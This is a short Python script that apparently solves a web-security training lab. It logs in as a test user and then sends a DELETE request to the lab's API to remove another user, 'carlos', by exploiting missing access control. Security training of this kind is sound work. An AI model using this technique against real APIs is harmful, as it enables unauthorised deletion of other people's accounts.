import requests
from bs4 import BeautifulSoup
import json

# Set the target lab site URL
site = '0a0900a9048951f7824a5bf1009a0039.web-security-academy.net'
# Create a session to maintain cookies across requests
s = requests.Session()

# Build the login page URL
login_url = f'https://{site}/login'
# Get the login page to extract CSRF token
login_page = s.get(login_url)
# Parse the HTML response to find elements
soup = BeautifulSoup(login_page.text, 'html.parser')
# Find the CSRF token input field
csrf_input = soup.find('input', {'name': 'csrf'})
# Prepare login credentials
login_data = {'username': 'wiener', 'password': 'peter'}

# Add CSRF token to login data if found
if csrf_input:
    login_data['csrf'] = csrf_input['value']
# Submit login form to authenticate
s.post(login_url, data=login_data)

# Request the API root endpoint to get documentation
api_docs = s.get(f'https://{site}/api')

# Most Sketchy Line
# Send DELETE request to remove carlos user
delete_resp = s.delete(f'https://{site}/api/user/carlos')


# Print the HTTP status code of delete operation
print(f"Delete status: {delete_resp.status_code}")
# Print the response body from delete operation
print("Response:", delete_resp.text)
